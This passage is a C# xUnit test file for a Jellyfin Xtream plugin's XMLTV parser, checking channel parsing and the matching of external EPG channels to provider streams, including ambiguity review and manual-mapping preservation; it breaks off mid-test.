// Copyright (C) 2024  Roland Breitschaft

// This program is free software: you can redistribute it and/or modify
// it under the terms of the GNU General Public License as published by
// the Free Software Foundation, either version 3 of the License, or
// (at your option) any later version.

// This program is distributed in the hope that it will be useful,
// but WITHOUT ANY WARRANTY; without even the implied warranty of
// MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
// GNU General Public License for more details.

// You should have received a copy of the GNU General Public License
// along with this program.  If not, see <https://www.gnu.org/licenses/>.

using System;
using System.Collections.Generic;
using System.Linq;
using Jellyfin.Xtream.Library.Client.Models;
using Jellyfin.Xtream.Library.Configuration;
using Jellyfin.Xtream.Library.Service;
using Microsoft.Extensions.Logging;
using Moq;
using Xunit;

namespace Jellyfin.Xtream.Library.Tests.Service;

/// <summary>
/// Tests for ExternalXmltvParser.
/// </summary>
public class ExternalXmltvParserTests
{
    private readonly ExternalXmltvParser _parser;

    public ExternalXmltvParserTests()
    {
        var loggerFactory = new MockLoggerFactory();
        _parser = new ExternalXmltvParser(loggerFactory.CreateLogger<ExternalXmltvParser>());
    }

    /// <summary>
    /// Helper method to create provider configurations for testing.
    /// </summary>
    private static List<ProviderConfig> CreateProviderConfigs()
    {
        return new List<ProviderConfig>
        {
            new ProviderConfig { ProviderId = "provider-0", Name = "Provider_0", BaseUrl = "http://provider0.com" },
            new ProviderConfig { ProviderId = "provider-1", Name = "Provider_1", BaseUrl = "http://provider1.com" },
            new ProviderConfig { ProviderId = "provider-2", Name = "Provider_2", BaseUrl = "http://provider2.com" },
        };
    }

    private class MockLoggerFactory
    {
        public ILogger<T> CreateLogger<T>()
        {
            return new MockLogger<T>();
        }
    }

    private class MockLogger<T> : ILogger<T>
    {
        public IDisposable? BeginScope<TState>(TState state)
            where TState : notnull
        {
            return null;
        }

        public bool IsEnabled(LogLevel logLevel) => false;

        public void Log<TState>(LogLevel logLevel, EventId eventId, TState state, Exception? exception, Func<TState, Exception?, string> formatter)
        {
        }
    }

    private const string SampleXmltvWithChannels = @"<?xml version=""1.0"" encoding=""UTF-8""?>
<tv>
  <channel id=""channel1"">
    <display-name lang=""en"">Sky Sports</display-name>
    <icon src=""http://example.com/sky.png"" />
  </channel>
  <channel id=""channel2"">
    <display-name lang=""en"">DAZN</display-name>
    <display-name lang=""de"">DAZN DE</display-name>
  </channel>
  <channel id=""channel3"">
    <display-name>Unknown Channel</display-name>
  </channel>
  <programme start=""20261213101606 +0100"" stop=""20261213111606 +0100"" channel=""channel1"">
    <title>Test Programme</title>
  </programme>
</tv>";

    private const string InvalidXmltvNoRoot = @"<?xml version=""1.0""?>
<invalid>
  <notTV />
</invalid>";

    [Fact]
    public void ParseXmltvChannels_WithValidXmlAndChannels_ReturnsChannels()
    {
        var source = new ExternalXmltvSource { SourceId = "test", SourceUrl = "http://test.com" };

        var result = _parser.ParseXmltvChannels(SampleXmltvWithChannels, source);

        Assert.Equal(3, result.Count);
        Assert.Equal("channel1", result[0].ChannelId);
        Assert.Contains("Sky Sports", result[0].DisplayNames);
        Assert.Equal("http://example.com/sky.png", result[0].IconUrl);
        Assert.Equal("channel2", result[1].ChannelId);
        Assert.Contains("DAZN", result[1].DisplayNames);
        Assert.Contains("DAZN DE", result[1].DisplayNames);
        Assert.Null(source.LastParseError);
        Assert.NotEqual(DateTime.MinValue, source.LastParseUtc);
    }

    [Fact]
    public void ParseXmltvChannels_WithInvalidXml_StoresErrorAndReturnsEmpty()
    {
        var source = new ExternalXmltvSource { SourceId = "test", SourceUrl = "http://test.com" };

        var result = _parser.ParseXmltvChannels(InvalidXmltvNoRoot, source);

        Assert.Empty(result);
        Assert.NotNull(source.LastParseError);
        Assert.Contains("Root element", source.LastParseError);
    }

    [Fact]
    public void MatchChannels_WithPerfectNameMatch_CreatesMapping()
    {
        var source = new ExternalXmltvSource { SourceId = "test", SourceUrl = "http://test.com" };
        var xmltvChannels = new List<XmltvChannel>
        {
            new() { ChannelId = "ch1", DisplayNames = new List<string> { "Sky Sports" } },
        };

        var xtreamChannels = new List<LiveStreamInfo>
        {
            new()
            {
                ProviderIndex = 0,
                StreamId = 100,
                Name = "Sky Sports",
                CategoryId = 1,
                IsAdult = false,
            },
        };

        _parser.MatchChannels(xmltvChannels, xtreamChannels, source, CreateProviderConfigs());

        Assert.Single(source.ChannelMappings);
        Assert.Equal("ch1", source.ChannelMappings[0].ExternalChannelId);
        Assert.Equal("provider-0", source.ChannelMappings[0].ProviderId);
        Assert.Equal(100, source.ChannelMappings[0].StreamId);
        Assert.Empty(source.AmbiguousMappings);
        Assert.Empty(source.UnmappedChannelIds);
    }

    [Fact]
    public void MatchChannels_WithNormalizedNameMatch_CreatesMapping()
    {
        var source = new ExternalXmltvSource { SourceId = "test", SourceUrl = "http://test.com" };
        var xmltvChannels = new List<XmltvChannel>
        {
            new() { ChannelId = "ch1", DisplayNames = new List<string> { "SKY SPORTS" } }, // Uppercase
        };

        var xtreamChannels = new List<LiveStreamInfo>
        {
            new()
            {
                ProviderIndex = 0,
                StreamId = 100,
                Name = "Sky Sports", // Mixed case
                CategoryId = 1,
                IsAdult = false,
            },
        };

        _parser.MatchChannels(xmltvChannels, xtreamChannels, source, CreateProviderConfigs());

        Assert.Single(source.ChannelMappings);
    }

    [Fact]
    public void MatchChannels_WithPrefixMatch_DoesNotGuessDifferentChannel()
    {
        var source = new ExternalXmltvSource { SourceId = "test", SourceUrl = "http://test.com" };
        var xmltvChannels = new List<XmltvChannel>
        {
            new() { ChannelId = "ch1", DisplayNames = new List<string> { "Sky Sports Premier League" } },
        };

        var xtreamChannels = new List<LiveStreamInfo>
        {
            new()
            {
                ProviderIndex = 0,
                StreamId = 100,
                Name = "Sky Sports",
                CategoryId = 1,
                IsAdult = false,
            },
        };

        _parser.MatchChannels(xmltvChannels, xtreamChannels, source, CreateProviderConfigs());

        Assert.Empty(source.ChannelMappings);
        Assert.Equal("ch1", Assert.Single(source.UnmappedChannelIds));
    }

    [Theory]
    [InlineData("DAZN 1", "DAZN 2")]
    [InlineData("DAZN", "DAZN 1")]
    [InlineData("DAZN 1", "DAZN 10")]
    [InlineData("DAZN 1 DE", "DAZN 1 AT")]
    [InlineData("DAZN SD", "DAZN")]
    [InlineData("DAZN 1 4K", "DAZN 1")]
    [InlineData("Channel +1", "Channel 1")]
    [InlineData("Sky Sports F1+1", "Sky Sports F11")]
    [InlineData("BBC One London", "BBC One Scotland")]
    [InlineData("BBC One", "BBC One London")]
    [InlineData("Sky Sports F1", "Sky Sports F2")]
    [InlineData("Sky Sports F1", "Sky Sports Formula 1")]
    [InlineData("Sky Sports F1", "Sky Sports")]
    [InlineData("Sports Network East", "Sports Network West")]
    public void MatchChannels_DistinctNamesWithOneCandidate_AreNotGuessed(string xmlName, string streamName)
    {
        var source = new ExternalXmltvSource();
        var xmltvChannels = new List<XmltvChannel> { new() { ChannelId = "ch1", DisplayNames = new List<string> { xmlName } } };
        var xtreamChannels = new List<LiveStreamInfo> { new() { ProviderIndex = 0, StreamId = 100, Name = streamName } };

        _parser.MatchChannels(xmltvChannels, xtreamChannels, source, CreateProviderConfigs());

        Assert.Empty(source.ChannelMappings);
        Assert.Empty(source.AmbiguousMappings);
        Assert.Equal("ch1", Assert.Single(source.UnmappedChannelIds));
    }

    [Theory]
    [InlineData("DAZN 1", "DAZN 1 HD")]
    [InlineData("BBC One London HD", "BBC One London")]
    [InlineData("Sky Sports F1 HD", "Sky Sports F1")]
    [InlineData("Sky Sports Formula 1 HD", "Sky Sports Formula 1")]
    public void MatchChannels_ExplicitSameNameAndQualityVariant_Maps(string xmlName, string streamName)
    {
        var source = new ExternalXmltvSource();
        var xmltvChannels = new List<XmltvChannel> { new() { ChannelId = "ch1", DisplayNames = new List<string> { xmlName } } };
        var xtreamChannels = new List<LiveStreamInfo> { new() { ProviderIndex = 1, StreamId = 100, Name = streamName } };

        _parser.MatchChannels(xmltvChannels, xtreamChannels, source, CreateProviderConfigs());

        var mapping = Assert.Single(source.ChannelMappings);
        Assert.Equal("provider-1", mapping.ProviderId);
        Assert.Equal(100, mapping.StreamId);
    }

    [Fact]
    public void MatchChannels_NumberedCandidates_OnlyMatchesSameNumber()
    {
        var source = new ExternalXmltvSource();
        var xmltvChannels = new List<XmltvChannel> { new() { ChannelId = "ch1", DisplayNames = new List<string> { "DAZN 1" } } };
        var xtreamChannels = new List<LiveStreamInfo>
        {
            new() { ProviderIndex = 0, StreamId = 100, Name = "DAZN 1" },
            new() { ProviderIndex = 0, StreamId = 101, Name = "DAZN 2" },
        };

        _parser.MatchChannels(xmltvChannels, xtreamChannels, source, CreateProviderConfigs());

        Assert.Equal(100, Assert.Single(source.ChannelMappings).StreamId);
        Assert.Empty(source.AmbiguousMappings);
    }

    [Fact]
    public void MatchChannels_SkyFormula1_UsesExplicitXmltvDisplayName()
    {
        var source = new ExternalXmltvSource();
        var xmltvChannels = new List<XmltvChannel>
        {
            new() { ChannelId = "ch1", DisplayNames = new List<string> { "Sky Sports F1", "Sky Sports Formula 1" } },
        };
        var xtreamChannels = new List<LiveStreamInfo> { new() { ProviderIndex = 0, StreamId = 100, Name = "Sky Sports Formula 1 HD" } };

        _parser.MatchChannels(xmltvChannels, xtreamChannels, source, CreateProviderConfigs());

        Assert.Equal(100, Assert.Single(source.ChannelMappings).StreamId);
    }

    [Theory]
    [InlineData("DAZN1.ca", "CA - DAZN 1", "CA: DAZN 1 PPV", "CA: DAZN 10 PPV")]
    [InlineData("DAZN2.ca", "CA - DAZN 2", "CA: DAZN 2 PPV", "CA: DAZN 20 PPV")]
    public void MatchChannels_ConflictingNumberedAliases_SingleCandidateRequiresReview(
        string id,
        string firstName,
        string secondName,
        string conflictingName)
    {
        var source = new ExternalXmltvSource();
        var xmltvChannels = new List<XmltvChannel>
        {
            new() { ChannelId = id, DisplayNames = new List<string> { firstName, secondName, conflictingName } },
        };
        var xtreamChannels = new List<LiveStreamInfo>
        {
            new() { ProviderIndex = 1, StreamId = 100, Name = conflictingName },
        };

        _parser.MatchChannels(xmltvChannels, xtreamChannels, source, CreateProviderConfigs());

        Assert.Empty(source.ChannelMappings);
        Assert.Empty(source.UnmappedChannelIds);
        var ambiguous = Assert.Single(source.AmbiguousMappings);
        Assert.Equal(id, ambiguous.ExternalChannelId);
        var candidate = Assert.Single(ambiguous.Candidates);
        Assert.Equal("provider-1", candidate.ProviderId);
        Assert.Equal(100, candidate.StreamId);
    }

    [Fact]
    public void MatchChannels_ConflictingSkyArtsAlias_RequiresReviewWithAllProviderCandidates()
    {
        var source = new ExternalXmltvSource();
        var xmltvChannels = new List<XmltvChannel>
        {
            new() { ChannelId = "sky-f1", DisplayNames = new List<string> { "UK: Sky Sports F1", "UK: Sky Arts HD" } },
        };
        var xtreamChannels = new List<LiveStreamInfo>
        {
            new() { ProviderIndex = 1, StreamId = 100, Name = "UK: Sky Arts HD" },
            new() { ProviderIndex = 0, StreamId = 100, Name = "UK: Sky Arts" },
        };

        _parser.MatchChannels(xmltvChannels, xtreamChannels, source, CreateProviderConfigs());

        Assert.Empty(source.ChannelMappings);
        var candidates = Assert.Single(source.AmbiguousMappings).Candidates;
        Assert.Collection(
            candidates,
            c =>
            {
                Assert.Equal("provider-1", c.ProviderId);
                Assert.Equal(100, c.StreamId);
            },
            c =>
            {
                Assert.Equal("provider-0", c.ProviderId);
                Assert.Equal(100, c.StreamId);
            });
    }

    [Fact]
    public void MatchChannels_ConflictingSkyArtsAlias_SingleCandidateRequiresReview()
    {
        var source = new ExternalXmltvSource();
        var xmltvChannels = new List<XmltvChannel>
        {
            new() { ChannelId = "sky-f1", DisplayNames = new List<string> { "Sky Sports F1", "Sky Arts" } },
        };
        var xtreamChannels = new List<LiveStreamInfo> { new() { ProviderIndex = 0, StreamId = 100, Name = "Sky Arts" } };

        _parser.MatchChannels(xmltvChannels, xtreamChannels, source, CreateProviderConfigs());

        Assert.Empty(source.ChannelMappings);
        Assert.Equal(100, Assert.Single(Assert.Single(source.AmbiguousMappings).Candidates).StreamId);
    }

    [Fact]
    public void MatchChannels_ConflictingAliasesWithoutCandidates_StillRequireReview()
    {
        var source = new ExternalXmltvSource();
        var xmltvChannels = new List<XmltvChannel>
        {
            new() { ChannelId = "ch1", DisplayNames = new List<string> { "DAZN 1", "DAZN 10" } },
        };
        var xtreamChannels = new List<LiveStreamInfo> { new() { ProviderIndex = 0, StreamId = 100, Name = "Unrelated" } };

        _parser.MatchChannels(xmltvChannels, xtreamChannels, source, CreateProviderConfigs());

        Assert.Empty(source.ChannelMappings);
        Assert.Empty(source.UnmappedChannelIds);
        Assert.Empty(Assert.Single(source.AmbiguousMappings).Candidates);
    }

    [Theory]
    [InlineData("CA - DAZN 1 HD", "CA: DAZN 1")]
    [InlineData("Sky Sports F1", "Sky Sports Formula 1 HD")]
    public void MatchChannels_ConsistentAliases_StillMatch(string firstName, string secondName)
    {
        var source = new ExternalXmltvSource();
        var xmltvChannels = new List<XmltvChannel>
        {
            new() { ChannelId = "ch1", DisplayNames = new List<string> { firstName, secondName } },
        };
        var xtreamChannels = new List<LiveStreamInfo> { new() { ProviderIndex = 0, StreamId = 100, Name = secondName } };

        _parser.MatchChannels(xmltvChannels, xtreamChannels, source, CreateProviderConfigs());

        Assert.Equal(100, Assert.Single(source.ChannelMappings).StreamId);
        Assert.Empty(source.AmbiguousMappings);
    }

    [Theory]
    [InlineData("CA: DAZN 1", "US: DAZN 1")]
    [InlineData("CA: DAZN 1", "CA: DAZN 1 PPV")]
    [InlineData("Sky Sports F1", "Sky Sports F11")]
    public void MatchChannels_RegionPpvAndNumberDifferences_RequireReview(string firstName, string secondName)
    {
        var source = new ExternalXmltvSource();
        var xmltvChannels = new List<XmltvChannel>
        {
            new() { ChannelId = "ch1", DisplayNames = new List<string> { firstName, secondName } },
        };
        var xtreamChannels = new List<LiveStreamInfo> { new() { ProviderIndex = 0, StreamId = 100, Name = firstName } };

        _parser.MatchChannels(xmltvChannels, xtreamChannels, source, CreateProviderConfigs());

        Assert.Empty(source.ChannelMappings);
        Assert.Single(Assert.Single(source.AmbiguousMappings).Candidates);
    }

    [Theory]
    [InlineData(true)]
    [InlineData(false)]
    public void MatchChannels_ConflictingAliases_OnlyPreservesManualMapping(bool isManual)
    {
        var timestamp = DateTime.UtcNow.AddDays(-1);
        var source = new ExternalXmltvSource();
        source.ChannelMappings.Add(new ExternalChannelMapping
        {
            ExternalChannelId = "DAZN1.ca",
            ProviderId = "provider-1",
            StreamId = 100,
            IsManual = isManual,
            LastVerifiedUtc = timestamp,
        });
        var xmltvChannels = new List<XmltvChannel>
        {
            new() { ChannelId = "DAZN1.ca", DisplayNames = new List<string> { "DAZN 1", "DAZN 10" } },
        };
        var xtreamChannels = new List<LiveStreamInfo> { new() { ProviderIndex = 0, StreamId = 200, Name = "DAZN 10" } };

        _parser.MatchChannels(xmltvChannels, xtreamChannels, source, CreateProviderConfigs());

        if (isManual)
        {
            var mapping = Assert.Single(source.ChannelMappings);
            Assert.True(mapping.IsManual);
            Assert.Equal("provider-1", mapping.ProviderId);
            Assert.Equal(100, mapping.StreamId);
            Assert.Equal(timestamp, mapping.LastVerifiedUtc);
            Assert.Empty(source.AmbiguousMappings);
        }
        else
        {
            Assert.Empty(source.ChannelMappings);
            var candidate = Assert.Single(Assert.Single(source.AmbiguousMappings).Candidates);
            Assert.Equal("provider-0", candidate.ProviderId);
            Assert.Equal(200, candidate.StreamId);
        }
    }

    [Fact]
    public void MatchChannels_DuplicateExternalIds_ReviewConflictingAliasesTogether()
    {
        var source = new ExternalXmltvSource();
        var xmltvChannels = new List<XmltvChannel>
        {
            new() { ChannelId = "DAZN1.ca", DisplayNames = new List<string> { "DAZN 1" } },
            new() { ChannelId = "DAZN1.ca", DisplayNames = new List<string> { "DAZN 10" } },
        };
        var xtreamChannels = new List<LiveStreamInfo> { new() { ProviderIndex = 0, StreamId = 100, Name = "DAZN 1" } };

        _parser.MatchChannels(xmltvChannels, xtreamChannels, source, CreateProviderConfigs());

        Assert.Empty(source.ChannelMappings);
        Assert.Single(Assert.Single(source.AmbiguousMappings).Candidates);
    }

    [Theory]
    [InlineData(true)]
    [InlineData(false)]
    public void MatchChannels_CompetingExternalIds_RequireReviewRegardlessOfOrder(bool reverse)
    {
        var source = new ExternalXmltvSource();
        var xmltvChannels = new List<XmltvChannel>
        {
            new() { ChannelId = "first", DisplayNames = new List<string> { "News" } },
            new() { ChannelId = "second", DisplayNames = new List<string> { "News HD" } },
        };
        if (reverse)
        {
            xmltvChannels.Reverse();
        }

        var xtreamChannels = new List<LiveStreamInfo> { new() { ProviderIndex = 0, StreamId = 100, Name = "News" } };

        _parser.MatchChannels(xmltvChannels, xtreamChannels, source, CreateProviderConfigs());

        Assert.Empty(source.ChannelMappings);
        Assert.Equal(2, source.AmbiguousMappings.Count);
        Assert.Equal(xmltvChannels.Select(c => c.ChannelId), source.AmbiguousMappings.Select(a => a.ExternalChannelId));
        Assert.All(source.AmbiguousMappings, review =>
        {
            var candidate = Assert.Single(review.Candidates);
            Assert.Equal("provider-0", candidate.ProviderId);
            Assert.Equal(100, candidate.StreamId);
        });
    }

    [Fact]
    public void MatchChannels_SameStreamIdWithDifferentProviders_DoesNotCollide()
    {
        var source = new ExternalXmltvSource();
        var xmltvChannels = new List<XmltvChannel>
        {
            new() { ChannelId = "news", DisplayNames = new List<string> { "News" } },
            new() { ChannelId = "sport", DisplayNames = new List<string> { "Sport" } },
        };
        var xtreamChannels = new List<LiveStreamInfo>
        {
            new() { ProviderIndex = 0, StreamId = 100, Name = "News" },
            new() { ProviderIndex = 1, StreamId = 100, Name = "Sport" },
        };

        _parser.MatchChannels(xmltvChannels, xtreamChannels, source, CreateProviderConfigs());

        Assert.Equal(2, source.ChannelMappings.Count);
        Assert.Contains(source.ChannelMappings, m => m.ExternalChannelId == "news" && m.ProviderId == "provider-0");
        Assert.Contains(source.ChannelMappings, m => m.ExternalChannelId == "sport" && m.ProviderId == "provider-1");
        Assert.Empty(source.AmbiguousMappings);
    }

    [Theory]
    [InlineData(true)]
    [InlineData(false)]
    public void MatchChannels_ManualTarget_BlocksCompetingAutomaticMapping(bool enableAutoMatch)
    {
        var source = new ExternalXmltvSource { EnableAutoMatch = enableAutoMatch };
        var manual = new ExternalChannelMapping { ExternalChannelId = "manual", ProviderId = "provider-0", StreamId = 100, IsManual = true };
        source.ChannelMappings.Add(manual);
        source.ChannelMappings.Add(new ExternalChannelMapping { ExternalChannelId = "auto", ProviderId = "provider-0", StreamId = 100 });
        var xmltvChannels = new List<XmltvChannel>
        {
            new() { ChannelId = "manual", DisplayNames = new List<string> { "News" } },
            new() { ChannelId = "auto", DisplayNames = new List<string> { "News" } },
        };
        var xtreamChannels = new List<LiveStreamInfo> { new() { ProviderIndex = 0, StreamId = 100, Name = "News" } };

        _parser.MatchChannels(xmltvChannels, xtreamChannels, source, CreateProviderConfigs());

        Assert.Same(manual, Assert.Single(source.ChannelMappings));
        var review = Assert.Single(source.AmbiguousMappings);
        Assert.Equal("auto", review.ExternalChannelId);
        Assert.Equal(100, Assert.Single(review.Candidates).StreamId);
    }

    [Fact]
    public void MatchChannels_AutoMatchDisabled_CompetingLegacyMappingsRequireReview()
    {
        var source = new ExternalXmltvSource { EnableAutoMatch = false };
        source.ChannelMappings.Add(new ExternalChannelMapping { ExternalChannelId = "first", ProviderId = "provider-0", StreamId = 100 });
        source.ChannelMappings.Add(new ExternalChannelMapping { ExternalChannelId = "second", ProviderId = "provider-0", StreamId = 100 });
        var xmltvChannels = new List<XmltvChannel>
        {
            new() { ChannelId = "first", DisplayNames = new List<string> { "News" } },
            new() { ChannelId = "second", DisplayNames = new List<string> { "News" } },
        };
        var xtreamChannels = new List<LiveStreamInfo> { new() { ProviderIndex = 0, StreamId = 100, Name = "News" } };

        _parser.MatchChannels(xmltvChannels, xtreamChannels, source, CreateProviderConfigs());

        Assert.Empty(source.ChannelMappings);
        Assert.Equal(2, source.AmbiguousMappings.Count);
        Assert.All(source.AmbiguousMappings, review => Assert.Single(review.Candidates));
    }

    [Fact]
    public void MatchChannels_UnrelatedSavedTarget_BlocksCompetingAutomaticMapping()
    {
        var source = new ExternalXmltvSource();
        var existing = new ExternalChannelMapping { ExternalChannelId = "absent", ProviderId = "provider-0", StreamId = 100 };
        source.ChannelMappings.Add(existing);
        var xmltvChannels = new List<XmltvChannel>
        {
            new() { ChannelId = "present", DisplayNames = new List<string> { "News" } },
        };
        var xtreamChannels = new List<LiveStreamInfo> { new() { ProviderIndex = 0, StreamId = 100, Name = "News" } };

        _parser.MatchChannels(xmltvChannels, xtreamChannels, source, CreateProviderConfigs());

        Assert.Same(existing, Assert.Single(source.ChannelMappings));
        Assert.Equal("present", Assert.Single(source.AmbiguousMappings).ExternalChannelId);
    }

    [Theory]
    [InlineData(8, false)]
    [InlineData(9, true)]
    public void MatchChannels_DisplayNameLimit_RequiresReviewWhenAliasesAreTruncated(int nameCount, bool truncated)
    {
        var source = new ExternalXmltvSource();
        var names = string.Concat(Enumerable.Repeat("<display-name>DAZN 1</display-name>", 8));
        if (nameCount > 8)
        {
            names += "<display-name>DAZN 10</display-name>";
        }

        var channels = _parser.ParseXmltvChannels($"<tv><channel id=\"ch1\">{names}</channel></tv>", source);
        var channel = Assert.Single(channels);
        Assert.Equal(truncated, channel.HasTruncatedDisplayNames);
        Assert.Equal(8, channel.DisplayNames.Count);
        var xtreamChannels = new List<LiveStreamInfo> { new() { ProviderIndex = 0, StreamId = 100, Name = "DAZN 1" } };

        _parser.MatchChannels(channels, xtreamChannels, source, CreateProviderConfigs());

        if (truncated)
        {
            Assert.Empty(source.ChannelMappings);
            Assert.Single(Assert.Single(source.AmbiguousMappings).Candidates);
        }
        else
        {
            Assert.Single(source.ChannelMappings);
            Assert.Empty(source.AmbiguousMappings);
        }
    }

    [Fact]
    public void MatchChannels_TruncatedAliasOnDuplicateId_RevalidatesLegacyAutomaticMapping()
    {
        var source = new ExternalXmltvSource { EnableAutoMatch = false };
        source.ChannelMappings.Add(new ExternalChannelMapping { ExternalChannelId = "ch1", ProviderId = "provider-0", StreamId = 100 });
        var xmltvChannels = new List<XmltvChannel>
        {
            new() { ChannelId = "ch1", DisplayNames = new List<string> { "News" } },
            new() { ChannelId = "ch1", DisplayNames = new List<string> { "News" }, HasTruncatedDisplayNames = true },
        };
        var xtreamChannels = new List<LiveStreamInfo> { new() { ProviderIndex = 0, StreamId = 100, Name = "News" } };

        _parser.MatchChannels(xmltvChannels, xtreamChannels, source, CreateProviderConfigs());

        Assert.Empty(source.ChannelMappings);
        Assert.Single(Assert.Single(source.AmbiguousMappings).Candidates);
    }

    [Theory]
    [InlineData(true)]
    [InlineData(false)]
    public void MatchChannels_TruncatedAliases_PreserveManualButReviewLegacyAutomatic(bool isManual)
    {
        var source = new ExternalXmltvSource();
        var mapping = new ExternalChannelMapping { ExternalChannelId = "ch1", ProviderId = "provider-0", StreamId = 100, IsManual = isManual };
        source.ChannelMappings.Add(mapping);
        var names = string.Concat(Enumerable.Repeat("<display-name>News</display-name>", 8));
        var xml = $"<tv><channel id=\"ch1\">{names}<display-name>Sport</display-name></channel></tv>";
        var xmltvChannels = _parser.ParseXmltvChannels(xml, source);
        var xtreamChannels = new List<LiveStreamInfo> { new() { ProviderIndex = 0, StreamId = 100, Name = "News" } };

        _parser.MatchChannels(xmltvChannels, xtreamChannels, source, CreateProviderConfigs());

        if (isManual)
        {
            Assert.Same(mapping, Assert.Single(source.ChannelMappings));
            Assert.Empty(source.AmbiguousMappings);
        }
        else
        {
            Assert.Empty(source.ChannelMappings);
            Assert.Single(Assert.Single(source.AmbiguousMappings).Candidates);
        }
    }

    [Fact]
    public void MatchChannels_AutoMatchDisabled_RevalidatesExistingWithoutCreatingNewMappings()
    {
        var source = new ExternalXmltvSource { EnableAutoMatch = false };
        var valid = new ExternalChannelMapping { ExternalChannelId = "valid", ProviderId = "provider-0", StreamId = 100 };
        var absent = new ExternalChannelMapping { ExternalChannelId = "absent", ProviderId = "provider-1", StreamId = 500 };
        source.ChannelMappings.Add(valid);
        source.ChannelMappings.Add(absent);
        source.ChannelMappings.Add(new ExternalChannelMapping { ExternalChannelId = "unsafe", ProviderId = "provider-1", StreamId = 200 });
        var xmltvChannels = new List<XmltvChannel>
        {
            new() { ChannelId = "valid", DisplayNames = new List<string> { "News" } },
            new() { ChannelId = "unsafe", DisplayNames = new List<string> { "DAZN 1", "DAZN 10" } },
            new() { ChannelId = "new", DisplayNames = new List<string> { "Sport" } },
        };
        var xtreamChannels = new List<LiveStreamInfo>
        {
            new() { ProviderIndex = 0, StreamId = 100, Name = "News" },
            new() { ProviderIndex = 1, StreamId = 200, Name = "DAZN 10" },
            new() { ProviderIndex = 0, StreamId = 300, Name = "Sport" },
        };

        _parser.MatchChannels(xmltvChannels, xtreamChannels, source, CreateProviderConfigs());

        Assert.Equal(2, source.ChannelMappings.Count);
        Assert.Contains(valid, source.ChannelMappings);
        Assert.Contains(absent, source.ChannelMappings);
        var review = Assert.Single(source.AmbiguousMappings);
        Assert.Equal("unsafe", review.ExternalChannelId);
        Assert.Equal(200, Assert.Single(review.Candidates).StreamId);
    }

    [Fact]
    public void MatchChannels_AutoMatchDisabled_ChangedTargetRequiresReview()
    {
        var source = new ExternalXmltvSource { EnableAutoMatch = false };
        source.ChannelMappings.Add(new ExternalChannelMapping { ExternalChannelId = "ch1", ProviderId = "provider-1", StreamId = 100 });
        var xmltvChannels = new List<XmltvChannel>
        {
            new() { ChannelId = "ch1", DisplayNames = new List<string> { "News" } },
        };
        var xtreamChannels = new List<LiveStreamInfo> { new() { ProviderIndex = 0, StreamId = 100, Name = "News" } };

        _parser.MatchChannels(xmltvChannels, xtreamChannels, source, CreateProviderConfigs());

        Assert.Empty(source.ChannelMappings);
        var candidate = Assert.Single(Assert.Single(source.AmbiguousMappings).Candidates);
        Assert.Equal("provider-0", candidate.ProviderId);
        Assert.Equal(100, candidate.StreamId);
    }

    [Fact]
    public void MatchChannels_RevalidatingCurrentIds_LeavesManualAndUnrelatedMappingsUntouched()
    {
        var source = new ExternalXmltvSource();
        var manual = new ExternalChannelMapping { ExternalChannelId = "ch1", ProviderId = "provider-1", StreamId = 100, IsManual = true };
        var unrelated = new ExternalChannelMapping { ExternalChannelId = "other", ProviderId = "provider-0", StreamId = 200 };
        source.ChannelMappings.Add(manual);
        source.ChannelMappings.Add(unrelated);
        source.ChannelMappings.Add(new ExternalChannelMapping { ExternalChannelId = "ch1", ProviderId = "provider-0", StreamId = 300 });
        var xmltvChannels = new List<XmltvChannel>
        {
            new() { ChannelId = "ch1", DisplayNames = new List<string> { "DAZN 1", "DAZN 10" } },
        };
        var xtreamChannels = new List<LiveStreamInfo> { new() { ProviderIndex = 0, StreamId = 300, Name = "DAZN 10" } };

        _parser.MatchChannels(xmltvChannels, xtreamChannels, source, CreateProviderConfigs());

        Assert.Equal(2, source.ChannelMappings.Count);
        Assert.Contains(manual, source.ChannelMappings);
        Assert.Contains(unrelated, source.ChannelMappings);
        Assert.Empty(source.AmbiguousMappings);
    }

    [Fact]
    public void MatchChannels_NoXtreamChannels_PreservesExistingMappingsAndReview()
    {
        var source = new ExternalXmltvSource();
        var mapping = new ExternalChannelMapping { ExternalChannelId = "ch1", ProviderId = "provider-0", StreamId = 100 };
        source.ChannelMappings.Add(mapping);
        source.AmbiguousMappings.Add(new ExternalAmbiguousMapping { ExternalChannelId = "other" });
        var xmltvChannels = new List<XmltvChannel>
        {
            new() { ChannelId = "ch1", DisplayNames = new List<string> { "DAZN 1", "DAZN 10" } },
        };

        _parser.MatchChannels(xmltvChannels, new List<LiveStreamInfo>(), source, CreateProviderConfigs());

        Assert.Same(mapping, Assert.Single(source.ChannelMappings));
        Assert.Equal("other", Assert.Single(source.AmbiguousMappings).ExternalChannelId);
    }

    [Fact]
    public void MatchChannels_SameStreamIdAcrossProviders_RemainsAmbiguous()
    {
        var source = new ExternalXmltvSource();
        var xmltvChannels = new List<XmltvChannel> { new() { ChannelId = "ch1", DisplayNames = new List<string> { "DAZN 1" } } };
        var xtreamChannels = new List<LiveStreamInfo>
        {
            new() { ProviderIndex = 0, StreamId = 100, Name = "DAZN 1 HD" },
            new() { ProviderIndex = 1, StreamId = 100, Name = "DAZN 1" },
        };

        _parser.MatchChannels(xmltvChannels, xtreamChannels, source, CreateProviderConfigs());

        Assert.Empty(source.ChannelMappings);
        var candidates = Assert.Single(source.AmbiguousMappings).Candidates;
        Assert.Equal(2, candidates.Count);
        Assert.Contains(candidates, c => c.ProviderId == "provider-0" && c.StreamId == 100);
        Assert.Contains(candidates, c => c.ProviderId == "provider-1" && c.StreamId == 100);
    }

    [Fact]
    public void MatchChannels_IndexedNames_PreserveInputOrderAndExistingMappings()
    {
        var source = new ExternalXmltvSource();
        source.ChannelMappings.Add(new ExternalChannelMapping
        {
            ExternalChannelId = "existing",
            ProviderId = "provider-0",
            StreamId = 999,
            IsManual = true,
        });
        var xmltvChannels = new List<XmltvChannel>
        {
            new() { ChannelId = "existing", DisplayNames = new List<string> { "DAZN 2" } },
            new() { ChannelId = "dazn", DisplayNames = new List<string> { "DAZN 1" } },
            new() { ChannelId = "dazn", DisplayNames = new List<string> { "DAZN 1 HD" } },
            new() { ChannelId = "bbc", DisplayNames = new List<string> { "BBC One HD", "BBC One" } },
        };
        var xtreamChannels = new List<LiveStreamInfo>
        {
            new() { ProviderIndex = 1, StreamId = 100, Name = "BBC One" },
            new() { ProviderIndex = 0, StreamId = 201, Name = "DAZN 2" },
            new() { ProviderIndex = 1, StreamId = 200, Name = "DAZN 1 HD" },
            new() { ProviderIndex = 0, StreamId = 100, Name = "BBC One HD" },
